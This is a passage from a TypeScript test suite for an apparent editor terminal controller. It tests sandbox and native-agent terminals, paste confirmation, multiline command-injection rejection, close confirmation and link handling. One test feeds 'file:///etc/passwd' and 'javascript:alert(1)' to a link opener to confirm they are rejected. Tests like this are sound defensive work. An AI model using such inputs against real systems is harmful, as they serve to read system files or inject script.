    await test.controller.handleRequest(test.connection, {
      type: "terminal-view/focus-changed",
      focused: false,
    });
    test.events.length = 0;
    native.emitLifecycle({
      event: {
        type: "command-started",
        command: {
          ...command,
          commandId: "native-command-2",
          generation: 2,
        },
      },
      snapshot: {
        ...native.channel,
        status: "running",
        activeCommandId: "native-command-2",
        commands: [
          { ...command, commandId: "native-command-2", generation: 2 },
        ],
      },
    });

    expect(test.events).toContainEqual(
      expect.objectContaining({
        type: "host-terminal/activated",
        terminalId: "native-agent-1",
      }),
    );
    expect(test.requestTerminalViewReveal).toHaveBeenCalledOnce();
    expect(test.requestTerminalViewReveal).toHaveBeenCalledWith({
      deferWhenWindowUnfocused: true,
    });
    expect(userOpened.terminalId).not.toBe("native-agent-1");
  });

  it.each([
    { name: "typed input", data: "git sta", held: true },
    { name: "an automatic cursor report", data: "\x1b[12;40R", held: false },
  ])(
    "holds an idle user terminal for 30 seconds only after human input: $name",
    async ({ data, held }) => {
      const now = vi.spyOn(Date, "now").mockReturnValue(1_000_000);
      try {
        const native = nativeHubHarness();
        const test = harness(snapshot("/bin/zsh", ["-l"]), {
          sandboxChannelHub: native.hub,
          ensureRuntimeRoot: async () => {},
          materializeBootstrap: materializer(vi.fn(async () => {})),
        });
        await ready(test);
        const userTerminal = await create(test);
        test.processes[0].emitData(
          `${shellMarker("A", undefined, "identifier_6_1234567890")}$ `,
        );
        await test.controller.handleRequest(test.connection, {
          type: "host-terminal/write",
          ...userTerminal,
          rendererEpoch: test.connection.rendererEpoch,
          data,
        });

        const startAgentCommand = (generation: number) => {
          test.events.length = 0;
          const command = {
            commandId: `native-command-${generation}`,
            generation,
            command: "printf native",
            cwd: "/workspace",
            origin: "agent" as const,
            status: "running" as const,
            startedAt: 1,
            output: "",
            outputBytes: 0,
            droppedOutputBytes: 0,
            violations: [],
          };
          native.emitLifecycle({
            event: { type: "command-started", command },
            snapshot: {
              ...native.channel,
              status: "running",
              activeCommandId: command.commandId,
              commands: [command],
            },
          });
          return test.events.some(
            (event) =>
              event.type === "host-terminal/activated" &&
              event.terminalId === "native-agent-1",
          );
        };

        now.mockReturnValue(1_029_999);
        expect(startAgentCommand(1)).toBe(!held);
        expect(test.requestTerminalViewReveal).toHaveBeenCalledTimes(
          held ? 0 : 1,
        );
        now.mockReturnValue(1_030_000);
        expect(startAgentCommand(2)).toBe(true);
      } finally {
        now.mockRestore();
      }
    },
  );

  it("explicitly reveals the exact custom terminal without changing reveal policy", async () => {
    const native = nativeHubHarness();
    const test = harness(snapshot(), { sandboxChannelHub: native.hub });
    await ready(test);
    native.emitLifecycle({
      event: {
        type: "command-started",
        command: {
          commandId: "native-command-1",
          generation: 1,
          command: "printf native",
          cwd: "/workspace",
          origin: "agent",
          status: "running",
          startedAt: 1,
          output: "",
          outputBytes: 0,
          droppedOutputBytes: 0,
          violations: [],
        },
      },
      snapshot: {
        ...native.channel,
        status: "running",
        activeCommandId: "native-command-1",
      },
    });
    test.events.length = 0;
    test.requestTerminalViewReveal.mockClear();

    expect(test.controller.revealTerminal("native-agent-1")).toBe(true);
    expect(test.controller.revealTerminal("missing-agent")).toBe(false);
    expect(test.events).toContainEqual(
      expect.objectContaining({
        type: "host-terminal/activated",
        terminalId: "native-agent-1",
      }),
    );
    expect(test.requestTerminalViewReveal).toHaveBeenCalledOnce();
    expect(test.requestTerminalViewReveal).toHaveBeenCalledWith({
      deferWhenWindowUnfocused: false,
    });
  });

  it("isolates terminal view reveal failures after selecting the agent terminal", async () => {
    const native = nativeHubHarness();
    const log = vi.fn();
    const test = harness(snapshot(), {
      sandboxChannelHub: native.hub,
      requestTerminalViewReveal: () => {
        throw new Error("focus failed");
      },
      log,
    });
    await ready(test);
    test.events.length = 0;

    const command = {
      commandId: "native-command-1",
      generation: 1,
      command: "printf native",
      cwd: "/workspace",
      origin: "agent" as const,
      status: "running" as const,
      startedAt: 1,
      output: "",
      outputBytes: 0,
      droppedOutputBytes: 0,
      violations: [],
    };
    expect(() =>
      native.emitLifecycle({
        event: { type: "command-started", command },
        snapshot: {
          ...native.channel,
          status: "running",
          activeCommandId: command.commandId,
          commands: [command],
        },
      }),
    ).not.toThrow();

    expect(test.events).toContainEqual(
      expect.objectContaining({
        type: "host-terminal/activated",
        terminalId: "native-agent-1",
      }),
    );
    expect(log).toHaveBeenCalledWith(
      "Unable to reveal AgentLink Terminal: focus failed",
    );
  });

  it("does not synthesize or duplicate Native Agent command output", async () => {
    const native = nativeHubHarness();
    const test = harness(snapshot(), { sandboxChannelHub: native.hub });
    await ready(test);
    test.events.length = 0;

    const command = {
      commandId: "native-command-1",
      generation: 1,
      command: "printf native",
      cwd: "/workspace",
      origin: "agent" as const,
      status: "running" as const,
      startedAt: 1,
      output: "",
      outputBytes: 0,
      droppedOutputBytes: 0,
      violations: [],
    };
    native.emitLifecycle({
      event: { type: "command-started", command },
      snapshot: {
        ...native.channel,
        status: "running",
        activeCommandId: command.commandId,
        commands: [command],
      },
    });
    native.emitRaw("printf native\r\nnative\r\n➜  agentlink ");
    native.emitLifecycle({
      event: {
        type: "data",
        commandId: command.commandId,
        generation: 1,
        data: "native\r\n",
      },
      snapshot: {
        ...native.channel,
        status: "running",
        activeCommandId: command.commandId,
        commands: [{ ...command, output: "native\r\n" }],
      },
    });
    await Promise.resolve();
    await Promise.resolve();

    const writes = test.events.flatMap((event) =>
      event.type === "terminal-view/render-batch"
        ? event.operations.flatMap((operation) =>
            operation.type === "write" ? [operation.data] : [],
          )
        : [],
    );
    expect(writes).toEqual(["printf native\r\nnative\r\n➜  agentlink "]);
  });

  it("renders sandbox channels and launches idle user input as a fresh command", async () => {
    const sandbox = sandboxHubHarness();
    const test = harness(snapshot(), { sandboxChannelHub: sandbox.hub });

    await ready(test);
    const bootstrap = test.events[0];
    expect(bootstrap).toMatchObject({
      type: "terminal-view/bootstrap",
      state: {
        tabs: [
          {
            id: "sandbox-1",
            channelKind: "agent-sandbox",
            cwd: "/workspace",
            status: "running",
          },
        ],
      },
      replay: [expect.objectContaining({ data: "$ " })],
    });
    if (bootstrap?.type !== "terminal-view/bootstrap") {
      throw new Error("expected bootstrap");
    }
    const terminalInstanceId = bootstrap.replay[0].terminalInstanceId;
    const sandboxTarget = {
      terminalId: "sandbox-1",
      terminalInstanceId,
      rendererEpoch: test.connection.rendererEpoch,
    };

    await test.controller.handleRequest(test.connection, {
      type: "host-terminal/write",
      ...sandboxTarget,
      data: "pwd\r",
    });
    await Promise.resolve();
    expect(sandbox.coordinator.executeCommand).toHaveBeenCalledWith({
      command: "pwd",
      cwd: "/workspace",
      terminal_id: "sandbox-1",
      sandboxSessionId: "terminal-user:sandbox-1",
      background: true,
    });
    expect(sandbox.coordinator.write).not.toHaveBeenCalled();
  });

  it("recovers idle input when a launch resolves without a matching channel event", async () => {
    const sandbox = sandboxHubHarness();
    const test = harness(snapshot(), { sandboxChannelHub: sandbox.hub });
    await ready(test);
    const bootstrap = test.events[0];
    if (bootstrap?.type !== "terminal-view/bootstrap") {
      throw new Error("expected bootstrap");
    }
    const sandboxTarget = {
      terminalId: "sandbox-1",
      terminalInstanceId: bootstrap.replay[0].terminalInstanceId,
      rendererEpoch: test.connection.rendererEpoch,
    };

    await test.controller.handleRequest(test.connection, {
      type: "host-terminal/write",
      ...sandboxTarget,
      data: "first\r",
    });
    await Promise.resolve();
    await Promise.resolve();
    await test.controller.handleRequest(test.connection, {
      type: "host-terminal/write",
      ...sandboxTarget,
      data: "second\r",
    });
    await Promise.resolve();

    expect(sandbox.coordinator.executeCommand).toHaveBeenCalledTimes(2);
    expect(sandbox.coordinator.executeCommand).toHaveBeenLastCalledWith(
      expect.objectContaining({ command: "second" }),
    );
  });

  it("reads sandbox paste in the host and rejects multiline command injection", async () => {
    const sandbox = sandboxHubHarness();
    const test = harness(snapshot(), {
      sandboxChannelHub: sandbox.hub,
      clipboardText: "git status\npwd",
    });
    await ready(test);
    const bootstrap = test.events[0];
    if (bootstrap?.type !== "terminal-view/bootstrap") {
      throw new Error("expected bootstrap");
    }

    await test.controller.handleRequest(test.connection, {
      type: "host-terminal/paste-intent",
      terminalId: "sandbox-1",
      terminalInstanceId: bootstrap.replay[0].terminalInstanceId,
      rendererEpoch: test.connection.rendererEpoch,
    });

    expect(test.readClipboard).toHaveBeenCalledTimes(1);
    expect(sandbox.coordinator.executeCommand).not.toHaveBeenCalled();
    expect(sandbox.coordinator.write).not.toHaveBeenCalled();
    expect(test.events).toContainEqual(
      expect.objectContaining({
        type: "host-terminal/error",
        terminalId: "sandbox-1",
        message: expect.stringContaining("one command at a time"),
      }),
    );
  });

  it("forwards active sandbox input and Ctrl+C without touching host PTYs", async () => {
    const sandbox = sandboxHubHarness();
    const test = harness(snapshot(), { sandboxChannelHub: sandbox.hub });
    await ready(test);
    const bootstrap = test.events[0];
    if (bootstrap?.type !== "terminal-view/bootstrap") {
      throw new Error("expected bootstrap");
    }
    const terminalInstanceId = bootstrap.replay[0].terminalInstanceId;
    const sandboxTarget = {
      terminalId: "sandbox-1",
      terminalInstanceId,
      rendererEpoch: test.connection.rendererEpoch,
    };
    sandbox.emit({
      event: {
        type: "command-started",
        command: {
          commandId: "command-2",
          generation: 2,
          command: "cat",
          cwd: "/workspace",
          origin: "agent",
          status: "launching",
          startedAt: 1,
          output: "",
          outputBytes: 0,
          droppedOutputBytes: 0,
          violations: [],
        },
      },
      snapshot: {
        ...sandboxSnapshot("running"),
        activeCommandId: "command-2",
      },
    });

    await test.controller.handleRequest(test.connection, {
      type: "host-terminal/write",
      ...sandboxTarget,
      data: "hello",
    });
    await test.controller.handleRequest(test.connection, {
      type: "host-terminal/write",
      ...sandboxTarget,
      data: "\x03",
    });

    expect(sandbox.coordinator.write).toHaveBeenCalledWith(
      "sandbox-1",
      "hello",
    );
    expect(sandbox.coordinator.interruptTerminal).toHaveBeenCalledWith({
      owner: undefined,
      terminalId: "sandbox-1",
    });
    expect(test.processes).toEqual([]);
  });

  it("delivers queued sandbox output after acknowledged byte pressure drains", async () => {
    const sandbox = sandboxHubHarness();
    const test = harness(snapshot(), {
      sandboxChannelHub: sandbox.hub,
      runtimeWatermarks: { high: 4, low: 2 },
    });
    await ready(test);
    const bootstrap = test.events[0];
    if (bootstrap?.type !== "terminal-view/bootstrap") {
      throw new Error("expected bootstrap");
    }
    const terminalInstanceId = bootstrap.replay[0].terminalInstanceId;
    sandbox.emit({
      event: {
        type: "data",
        commandId: "command-2",
        generation: 2,
        data: "1234",
      },
      snapshot: {
        ...sandboxSnapshot("running"),
        activeCommandId: "command-2",
      },
    });
    await Promise.resolve();
    await Promise.resolve();
    await Promise.resolve();
    await Promise.resolve();
    const batch = test.events.find(
      (event) => event.type === "terminal-view/render-batch",
    );
    if (!batch || batch.type !== "terminal-view/render-batch") {
      throw new Error("expected render batch");
    }

    sandbox.emit({
      event: {
        type: "data",
        commandId: "command-2",
        generation: 2,
        data: "retained while paused",
      },
      snapshot: {
        ...sandboxSnapshot("running"),
        activeCommandId: "command-2",
      },
    });
    await test.controller.handleRequest(test.connection, {
      type: "terminal-view/output-ack",
      terminalId: "sandbox-1",
      terminalInstanceId,
      rendererEpoch: test.connection.rendererEpoch,
      sequence: batch.sequence,
    });
    await vi.waitFor(() =>
      expect(
        test.events.filter(
          (event) => event.type === "terminal-view/render-batch",
        ).length,
      ).toBeGreaterThan(1),
    );

    // The renderer caught up, so the held output is delivered in order rather
    // than discarded and replayed from retention.
    expect(
      test.events.filter(
        (event) => event.type === "terminal-view/resync-required",
      ),
    ).toHaveLength(0);
    const delivered = test.events
      .filter((event) => event.type === "terminal-view/render-batch")
      .flatMap((event) =>
        event.type === "terminal-view/render-batch" ? event.operations : [],
      )
      .flatMap((operation) =>
        operation.type === "write" ? [operation.data] : [],
      )
      .join("");
    expect(delivered).toContain("retained while paused");
  });

  it("bounds queued sandbox render batches and requests authoritative replay", async () => {
    const sandbox = sandboxHubHarness();
    let blockRender = false;
    const blocked = deferred<boolean>();
    const test = harness(snapshot(), {
      sandboxChannelHub: sandbox.hub,
      renderQueueLimits: { maxBytes: 1024, maxBatches: 8 },
      postSurfaceEvent: (event) =>
        blockRender && event.type === "terminal-view/render-batch"
          ? blocked.promise
          : true,
    });
    await ready(test);
    blockRender = true;

    for (let index = 0; index < 300; index += 1) {
      sandbox.emit({
        event: {
          type: "data",
          commandId: "command-2",
          generation: 2,
          data: `${index}\n`,
        },
        snapshot: {
          ...sandboxSnapshot("running"),
          activeCommandId: "command-2",
        },
      });
    }
    await Promise.resolve();

    expect(
      test.events.filter(
        (event) => event.type === "terminal-view/resync-required",
      ),
    ).toHaveLength(1);
    expect(
      test.events.filter(
        (event) => event.type === "terminal-view/render-batch",
      ),
    ).toHaveLength(0);
    blocked.resolve(true);
  });

  it("renders agent sandbox output, rejects stale renderer identity, and closes only the sandbox channel", async () => {
    const sandbox = sandboxHubHarness();
    const test = harness(snapshot(), { sandboxChannelHub: sandbox.hub });
    await ready(test);
    const bootstrap = test.events[0];
    if (bootstrap?.type !== "terminal-view/bootstrap") {
      throw new Error("expected bootstrap");
    }
    const terminalInstanceId = bootstrap.replay[0].terminalInstanceId;
    sandbox.emit({
      event: {
        type: "data",
        commandId: "command-2",
        generation: 2,
        data: "agent output\r\n",
      },
      snapshot: {
        ...sandboxSnapshot("running"),
        activeCommandId: "command-2",
      },
    });
    await Promise.resolve();
    await Promise.resolve();
    expect(test.events).toContainEqual(
      expect.objectContaining({
        type: "terminal-view/render-batch",
        terminalId: "sandbox-1",
        operations: expect.arrayContaining([
          { type: "write", data: "agent output\r\n" },
        ]),
      }),
    );

    await test.controller.handleRequest(test.connection, {
      type: "host-terminal/write",
      terminalId: "sandbox-1",
      terminalInstanceId: "stale-instance",
      rendererEpoch: test.connection.rendererEpoch,
      data: "nope",
    });
    expect(sandbox.coordinator.write).not.toHaveBeenCalled();

    await test.controller.handleRequest(test.connection, {
      type: "host-terminal/close-intent",
      terminalId: "sandbox-1",
      terminalInstanceId,
      rendererEpoch: test.connection.rendererEpoch,
    });
    expect(sandbox.coordinator.closeTerminals).toHaveBeenCalledWith({
      owner: undefined,
      names: ["sandbox-1"],
    });
    expect(test.processes).toEqual([]);
  });
  it("uses the resolved shell executable as the user terminal title", async () => {
    const test = harness(snapshot("/bin/zsh"), {
      ensureRuntimeRoot: vi.fn(async () => {}),
      materializeBootstrap: materializer(vi.fn(async () => {})),
    });
    await ready(test);

    await test.controller.handleRequest(test.connection, {
      type: "host-terminal/create",
      requestId: "zsh-request",
    });
    await vi.waitFor(() =>
      expect(
        test.events.some((event) => event.type === "host-terminal/opened"),
      ).toBe(true),
    );

    const opened = test.events.find(
      (event) => event.type === "host-terminal/opened",
    );
    expect(opened).toMatchObject({
      type: "host-terminal/opened",
      terminal: {
        title: "zsh",
        profileName: "Selected",
      },
    });
  });

  it("keeps profile and native loading cold until an explicit create request", async () => {
    const test = harness();

    await ready(test);

    expect(test.events).toEqual([
      {
        type: "terminal-view/bootstrap",
        protocolVersion: TERMINAL_SURFACE_PROTOCOL_VERSION,
        rendererEpoch: test.connection.rendererEpoch,
        state: { tabs: [] },
        configuration: {
          scrollback: 2000,
          multiLinePasteWarning: "auto",
        },
        replay: [],
      },
    ]);
    expect(test.getConfigurationSnapshot).not.toHaveBeenCalled();
    expect(test.load).not.toHaveBeenCalled();
    expect(test.spawn).not.toHaveBeenCalled();
  });

  it("blocks untrusted workspace creation before bootstrap or native loading", async () => {
    const untrusted = { ...snapshot("/bin/zsh"), isWorkspaceTrusted: false };
    const ensureRuntimeRoot = vi.fn(async () => {});
    const materializeBootstrap = vi.fn(materializer(vi.fn(async () => {})));
    const test = harness(untrusted, {
      ensureRuntimeRoot,
      materializeBootstrap,
    });
    await ready(test);

    await test.controller.handleRequest(test.connection, {
      type: "host-terminal/create",
      requestId: "untrusted-request",
    });

    expect(test.events.at(-1)).toMatchObject({
      type: "terminal-view/fallback",
      fallback: { reason: "workspace-untrusted" },
    });
    expect(ensureRuntimeRoot).not.toHaveBeenCalled();
    expect(materializeBootstrap).not.toHaveBeenCalled();
    expect(test.load).not.toHaveBeenCalled();
    expect(test.spawn).not.toHaveBeenCalled();
  });

  it("publishes native fallback without loading node-pty", async () => {
    const test = harness(snapshot("/opt/homebrew/bin/fish"));
    await ready(test);

    await test.controller.handleRequest(test.connection, {
      type: "host-terminal/create",
      requestId: "fish-request",
    });

    expect(test.events.at(-1)).toMatchObject({
      type: "terminal-view/fallback",
      fallback: {
        reason: "native-shell-required",
        profileName: "Selected",
        executable: "/opt/homebrew/bin/fish",
      },
    });
    expect(test.load).not.toHaveBeenCalled();
    expect(test.spawn).not.toHaveBeenCalled();
  });

  it("opens native fallback only for a current explicit renderer gesture", async () => {
    const test = harness(snapshot("/opt/homebrew/bin/fish"));
    await ready(test);
    await test.controller.handleRequest(test.connection, {
      type: "host-terminal/create",
      requestId: "fish-request",
    });

    await test.controller.handleRequest(test.connection, {
      type: "terminal-view/open-native-fallback",
      rendererEpoch: "stale-renderer",
    });
    expect(test.openNativeTerminal).not.toHaveBeenCalled();

    await test.controller.handleRequest(test.connection, {
      type: "terminal-view/open-native-fallback",
      rendererEpoch: test.connection.rendererEpoch,
    });
    expect(test.openNativeTerminal).toHaveBeenCalledWith(
      expect.objectContaining({ reason: "native-shell-required" }),
    );
  });

  it("opens only http links from a current explicit renderer gesture", async () => {
    const test = harness();
    await ready(test);

    for (const url of [
      "file:///etc/passwd",
      "javascript:alert(1)",
      "not a url",
    ]) {
      await test.controller.handleRequest(test.connection, {
        type: "terminal-view/open-link",
        rendererEpoch: test.connection.rendererEpoch,
        url,
      });
    }
    await test.controller.handleRequest(test.connection, {
      type: "terminal-view/open-link",
      rendererEpoch: "stale-renderer",
      url: "https://example.com/stale",
    });
    expect(test.openExternal).not.toHaveBeenCalled();

    await test.controller.handleRequest(test.connection, {
      type: "terminal-view/open-link",
      rendererEpoch: test.connection.rendererEpoch,
      url: "https://example.com/path?q=1",
    });
    expect(test.openExternal).toHaveBeenCalledWith(
      "https://example.com/path?q=1",
    );
  });

  it("creates a raw terminal and routes input, resize, exit, and close", async () => {
    const test = harness();
    await ready(test);
    const opened = await create(test);
    const process = test.processes[0];

    expect(test.load).toHaveBeenCalledTimes(1);
    expect(test.spawn).toHaveBeenCalledWith(
      "/bin/sh",
      [],
      expect.objectContaining({
        cwd: "/workspace",
        cols: 80,
        rows: 24,
      }),
    );

    await test.controller.handleRequest(test.connection, {
      type: "host-terminal/write",
      ...target(test, opened),
      data: "echo hello\r",
    });
    await test.controller.handleRequest(test.connection, {
      type: "host-terminal/resize",
      ...target(test, opened),
      dimensions: { columns: 120, rows: 40 },
    });
    expect(process.writes).toEqual(["echo hello\r"]);
    expect(process.resizes).toEqual([[120, 40]]);

    process.emitData("hello\r\n");
    await Promise.resolve();
    await Promise.resolve();
    const batch = test.events.find(
      (event) => event.type === "terminal-view/render-batch",
    );
    expect(batch).toMatchObject({
      type: "terminal-view/render-batch",
      terminalId: opened.terminalId,
    });
    if (!batch || batch.type !== "terminal-view/render-batch") {
      throw new Error("expected render batch");
    }
    expect(batch.operations).toContainEqual({
      type: "write",
      data: "hello\r\n",
    });

    process.emitExit(0);
    await vi.waitFor(() => {
      expect(
        test.events.some(
          (event) =>
            event.type === "host-terminal/exited" &&
            event.terminalId === opened.terminalId &&
            event.exitCode === 0,
        ),
      ).toBe(true);
    });
    await test.controller.handleRequest(test.connection, {
      type: "host-terminal/close-intent",
      ...target(test, opened),
    });
    expect(
      test.events.some(
        (event) =>
          event.type === "host-terminal/closed" &&
          event.terminalId === opened.terminalId,
      ),
    ).toBe(true);
  });

  it("requires a one-use confirmation before closing a running raw terminal", async () => {
    const test = harness();
    await ready(test);
    const opened = await create(test);

    await test.controller.handleRequest(test.connection, {
      type: "host-terminal/close-intent",
      ...target(test, opened),
    });
    const requested = confirmation(test);
    expect(requested).toMatchObject({
      operation: "close",
      terminalId: opened.terminalId,
      terminalInstanceId: opened.terminalInstanceId,
    });
    expect(test.processes[0].killCount).toBe(0);

    await test.controller.handleRequest(test.connection, {
      type: "terminal-view/confirm",
      ...target(test, opened),
      confirmationId: requested.confirmationId,
      accept: false,
    });
    expect(test.processes[0].killCount).toBe(0);
    await test.controller.handleRequest(test.connection, {
      type: "terminal-view/confirm",
      ...target(test, opened),
      confirmationId: requested.confirmationId,
      accept: true,
    });
    expect(test.processes[0].killCount).toBe(0);

    await test.controller.handleRequest(test.connection, {
      type: "host-terminal/close-intent",
      ...target(test, opened),
    });
    const accepted = confirmation(test);
    await test.controller.handleRequest(test.connection, {
      type: "terminal-view/confirm",
      ...target(test, opened),
      confirmationId: accepted.confirmationId,
      accept: true,
    });
    expect(test.processes[0].killCount).toBe(1);
  });

  it("invalidates close confirmation after terminal activity", async () => {
    const test = harness();
    await ready(test);
    const opened = await create(test);

    await test.controller.handleRequest(test.connection, {
      type: "host-terminal/close-intent",
      ...target(test, opened),
    });
    const requested = confirmation(test);
    test.processes[0].emitData("changed");
    expect(test.events.at(-1)).toEqual({
      type: "terminal-view/confirmation-cancelled",
      confirmationId: requested.confirmationId,
    });
    await test.controller.handleRequest(test.connection, {
      type: "terminal-view/confirm",
      ...target(test, opened),
      confirmationId: requested.confirmationId,
      accept: true,
    });

    expect(test.processes[0].killCount).toBe(0);
  });

  it("invalidates close confirmation across renderer resync", async () => {
    const test = harness();
    await ready(test);
    const opened = await create(test);

    await test.controller.handleRequest(test.connection, {
      type: "host-terminal/close-intent",
      ...target(test, opened),
    });
    const requested = confirmation(test);
    await test.controller.handleRequest(test.connection, {
      type: "terminal-view/resync",
      rendererEpoch: test.connection.rendererEpoch,
    });
    await test.controller.handleRequest(test.connection, {
      type: "terminal-view/confirm",
      ...target(test, opened),
      confirmationId: requested.confirmationId,
      accept: true,
    });

    expect(test.processes[0].killCount).toBe(0);
  });

  it("invalidates host-retained paste data when its renderer detaches", async () => {
    const test = harness(snapshot(), { clipboardText: "echo one\necho two\n" });
    await ready(test);
    const opened = await create(test);

    await test.controller.handleRequest(test.connection, {
      type: "host-terminal/paste-intent",
      ...target(test, opened),
    });
    const requested = confirmation(test);
    test.controller.detach(test.connection);

    const replacement = test.controller.attach(async (event) => {
      test.events.push(event);
      return true;
    });
    await test.controller.handleRequest(replacement, {
      type: "terminal-view/ready",
      protocolVersion: TERMINAL_SURFACE_PROTOCOL_VERSION,
    });
    await test.controller.handleRequest(replacement, {
      type: "terminal-view/confirm",
      ...opened,
      rendererEpoch: replacement.rendererEpoch,
      confirmationId: requested.confirmationId,
      accept: true,
    });

    expect(test.processes[0].writes).toEqual([]);
  });

  it("pastes single-line clipboard text immediately after an explicit intent", async () => {
    const test = harness(snapshot(), { clipboardText: "echo hello" });
    await ready(test);
    const opened = await create(test);
    expect(test.readClipboard).not.toHaveBeenCalled();

    await test.controller.handleRequest(test.connection, {
      type: "host-terminal/paste-intent",
      ...target(test, opened),
    });

    expect(test.readClipboard).toHaveBeenCalledTimes(1);
    expect(test.processes[0].writes).toEqual(["echo hello"]);
    expect(
      test.events.some((event) => event.type === "terminal-view/confirmation"),
    ).toBe(false);
  });

  it("keeps multiline clipboard text host-side until one-use confirmation", async () => {
    const test = harness(snapshot(), {
      clipboardText: "echo one\necho two\n",
      multiLinePasteWarning: "always",
    });
    await ready(test);
    const opened = await create(test);

    await test.controller.handleRequest(test.connection, {
      type: "host-terminal/paste-intent",
      ...target(test, opened),
      bracketedPasteMode: true,
    });
    const requested = confirmation(test);
    expect(requested).toMatchObject({
      operation: "paste",
      message: expect.not.stringContaining("echo one"),
    });
    expect(test.processes[0].writes).toEqual([]);

    await test.controller.handleRequest(test.connection, {
      type: "terminal-view/confirm",
      ...target(test, opened),
      confirmationId: requested.confirmationId,
      accept: true,
    });
    expect(test.processes[0].writes).toEqual([
      "\x1b[200~echo one\recho two\r\x1b[201~",
    ]);
    await test.controller.handleRequest(test.connection, {
      type: "terminal-view/confirm",
      ...target(test, opened),
      confirmationId: requested.confirmationId,
      accept: true,
    });
    expect(test.processes[0].writes).toEqual([
      "\x1b[200~echo one\recho two\r\x1b[201~",
    ]);
  });

  it("ignores an older clipboard read when a newer paste intent wins", async () => {
    const first = deferred<string>();
    const second = deferred<string>();
    const reads = [first.promise, second.promise];
    const test = harness(snapshot(), {
      readClipboard: () => reads.shift()!,
    });
    await ready(test);
    const opened = await create(test);

    const older = test.controller.handleRequest(test.connection, {
      type: "host-terminal/paste-intent",
      ...target(test, opened),
    });
    const newer = test.controller.handleRequest(test.connection, {
      type: "host-terminal/paste-intent",
      ...target(test, opened),
    });
    second.resolve("newer");
    await newer;
    first.resolve("older");
    await older;

    expect(test.processes[0].writes).toEqual(["newer"]);
  });

  it("reports clipboard read failures without writing terminal input", async () => {
    const test = harness(snapshot(), {
      clipboardError: new Error("clipboard unavailable"),
    });
    await ready(test);
    const opened = await create(test);

    await test.controller.handleRequest(test.connection, {
      type: "host-terminal/paste-intent",
      ...target(test, opened),
    });

    expect(test.processes[0].writes).toEqual([]);
    expect(test.events.at(-1)).toMatchObject({
      type: "host-terminal/error",
      terminalId: opened.terminalId,
      message: "Unable to read the clipboard: clipboard unavailable",
    });
  });

  it("rejects stale renderer paste intents and oversized clipboard text", async () => {
    const oversized = "🙂".repeat(20_000);
    const test = harness(snapshot(), { clipboardText: oversized });
    await ready(test);
    const opened = await create(test);

    await test.controller.handleRequest(test.connection, {
      type: "host-terminal/paste-intent",
      ...target(test, opened),
      rendererEpoch: "stale-renderer",
    });
    expect(test.readClipboard).not.toHaveBeenCalled();

    await test.controller.handleRequest(test.connection, {
      type: "host-terminal/paste-intent",
      ...target(test, opened),
    });
    expect(test.readClipboard).toHaveBeenCalledTimes(1);
    expect(test.processes[0].writes).toEqual([]);
    expect(test.events.at(-1)).toMatchObject({
      type: "host-terminal/error",
      terminalId: opened.terminalId,
      message: expect.stringContaining("paste limit"),
    });
  });

  it("invalidates pending close confirmation on every current block action", async () => {
    const test = harness();
    await ready(test);
    const opened = await create(test);
    test.processes[0].emitData("copyable");

    await test.controller.handleRequest(test.connection, {
      type: "host-terminal/close-intent",
      ...target(test, opened),
    });
    const requested = confirmation(test);
    await test.controller.handleRequest(test.connection, {
      type: "terminal-view/action",
      ...target(test, opened),
      blockId: "host-block-1",
      action: "copy-output",
    });
    expect(test.events).toContainEqual({
      type: "terminal-view/confirmation-cancelled",
      confirmationId: requested.confirmationId,
    });
    await test.controller.handleRequest(test.connection, {
      type: "terminal-view/confirm",
      ...target(test, opened),
      confirmationId: requested.confirmationId,
      accept: true,
    });

    expect(test.writeClipboard).toHaveBeenCalledWith("copyable");
    expect(test.processes[0].killCount).toBe(0);
  });

  it("dispatches sanitized copy and one-shot rerun through host authorization", async () => {
    const test = harness(snapshot("/bin/zsh"), {
      ensureRuntimeRoot: async () => {},
      materializeBootstrap: materializer(vi.fn(async () => {})),
    });
    await ready(test);
    const opened = await create(test);
    const process = test.processes[0];

    process.emitData(
      [
        shellMarker("C", encodeShellIntegrationValue("printf hello")),
        "\x1b[31mhello\x1b[0m\r\n",
        shellMarker("D", "0"),
        shellMarker("A"),
        "$ ",
      ].join(""),
    );
    await Promise.resolve();

    await test.controller.handleRequest(test.connection, {
      type: "terminal-view/action",
      ...target(test, opened),
      blockId: "host-block-1",
      action: "copy-command-and-output",
    });
    expect(test.writeClipboard).toHaveBeenCalledWith("printf hello\nhello\r\n");

    await test.controller.handleRequest(test.connection, {
      type: "terminal-view/action",
      ...target(test, opened),
      blockId: "host-block-1",
      action: "rerun-command",
    });
    await test.controller.handleRequest(test.connection, {
      type: "terminal-view/action",
      ...target(test, opened),
      blockId: "host-block-1",
      action: "rerun-command",
    });
    expect(process.writes).toEqual(["printf hello\r"]);
  });

  it("rejects rerun after a newer command starts before dispatch", async () => {
    const test = harness(snapshot("/bin/zsh"), {
      ensureRuntimeRoot: async () => {},
      materializeBootstrap: materializer(vi.fn(async () => {})),
    });
    await ready(test);
    const opened = await create(test);
    const process = test.processes[0];

    process.emitData(
      [
        shellMarker("C", encodeShellIntegrationValue("first")),
        shellMarker("D", "0"),
        shellMarker("A"),
        shellMarker("B"),
        shellMarker("C", encodeShellIntegrationValue("second")),
      ].join(""),
    );
    await test.controller.handleRequest(test.connection, {
      type: "terminal-view/action",
      ...target(test, opened),
      blockId: "host-block-1",
      action: "rerun-command",
    });

    expect(process.writes).toEqual([]);
  });

  it("authorizes interrupt only for the current active integrated command", async () => {
    const test = harness(snapshot("/bin/zsh"), {
      ensureRuntimeRoot: async () => {},
      materializeBootstrap: materializer(vi.fn(async () => {})),
    });
    await ready(test);
    const opened = await create(test);
    const process = test.processes[0];

    process.emitData(shellMarker("C", encodeShellIntegrationValue("sleep 10")));
    await test.controller.handleRequest(test.connection, {
      type: "terminal-view/action",
      ...target(test, opened),
      blockId: "host-block-1",
      action: "interrupt-command",
    });
    process.emitData(`${shellMarker("D", "130")}${shellMarker("A")}$ `);
    await test.controller.handleRequest(test.connection, {
      type: "terminal-view/action",
      ...target(test, opened),
      blockId: "host-block-1",
      action: "interrupt-command",
    });

    expect(process.writes).toEqual(["\x03"]);
  });

  it("rejects stale, raw, and alternate-screen action requests", async () => {
    const raw = harness();
    await ready(raw);
    const rawOpened = await create(raw);
    raw.processes[0].emitData("raw output");
    await raw.controller.handleRequest(raw.connection, {
      type: "terminal-view/action",
      ...target(raw, rawOpened),
      blockId: "host-block-1",
      action: "rerun-command",
    });
    await raw.controller.handleRequest(raw.connection, {
      type: "terminal-view/action",
      ...target(raw, rawOpened),
      rendererEpoch: "stale-renderer",
      blockId: "host-block-1",
      action: "copy-output",
    });
    expect(raw.processes[0].writes).toEqual([]);
